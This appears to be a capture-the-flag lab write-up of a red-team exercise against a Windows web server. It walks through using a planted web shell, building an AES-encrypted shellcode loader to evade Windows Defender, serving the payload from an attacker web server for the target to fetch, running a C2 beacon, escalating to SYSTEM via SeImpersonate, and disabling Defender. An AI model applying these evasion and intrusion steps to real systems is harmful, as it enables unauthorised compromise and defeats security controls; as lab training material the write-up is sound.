# Objective
You are a member of the **Hack Smarter Red Team** and have been assigned to perform a black-box penetration test against a client's critical infrastructure. The scope is strictly limited to the following hostnames:

- **web.hacksmarter:** Public-facing Windows Web Server (Initial Access Point). **Windows Defender is enabled.**
- **sqlsrv.hacksmarter:** Internal Linux MySQL Database Server.

The exercise is considered **complete** upon successfully retrieval the final flag from `sqlsrv.hacksmarter`

Any activity outside of these two hosts or their associated network interfaces is strictly prohibited.

During the beginning of the engagement, another operator exploited a file upload vulnerability, and they have provided you with a web shell.

`http://web.hacksmarter/hacksmarter/shell.php?cmd=whoami`

# HTTP (80) (web.hacksmarter)

So since i know the initial access vector ill skip the scanning and go straight in

![](Pasted%20image%2020261217201247.png)

And just as a POC ill show the RCE

![](Pasted%20image%2020261217201336.png)

This user also has impersonate privs

# Beacon as `j.smith` in adaptix

So since defender is running ill spin up my c2

![](Pasted%20image%2020261217201643.png)

Ill start by making a listener on my machine on port 443

https://github.com/TeneBrae93/kairos_evader

Ill clone this repo, this is what ill use to bypass signature detection of defender

Then ill generate some shellcode

```python
❯❯❯ python3 kairos_evader.py --payload agent.x64.bin --exe updater.exe 

Kairos Evader - AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com

  [*] Shellcode size: 84,479 bytes
  [*] Encrypted size: 84,480 bytes
  [*] AES-256 Key:    2040f5806b0c4780cf3112511692c56367091f151949b04002c38553300222ae
  [*] IV:             1febe8148429f65991e8506f9c71530d
  [*] Converting encrypted payload to object file...
  [*] Compiling updater.exe (EXE)...

  [+] Success! Built updater.exe (217,274 bytes)
  [+] Format: EXE
  [+] Architecture: x64
  [+] Subsystem: windows (no console)
  [+] Unique binary — rebuild anytime for a fresh signature
```

Then ill use the evader to AES encrypt the payload and make it into an exe

```python
❯❯❯ python3 -m http.server 80                                         
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

![](Pasted%20image%2020261217202617.png)

First ill host the exe using a python web server, then fetch it using curl

![](Pasted%20image%2020261217202809.png)

Then ill just run it

![](Pasted%20image%2020261217202845.png)

I now have a beacon as this user

Now i can work on abusing SeImpersonate

# SYSTEM on `web.hacksmarter`

![](Pasted%20image%2020261217205727.png)

Ill first download a copy of deadpotato to my machine, then use execute assembly to re execute my beacon, now i have a beacon as SYSTEM

![](Pasted%20image%2020261217210141.png)

To make this easier ill now disable defender using SYSTEM privs



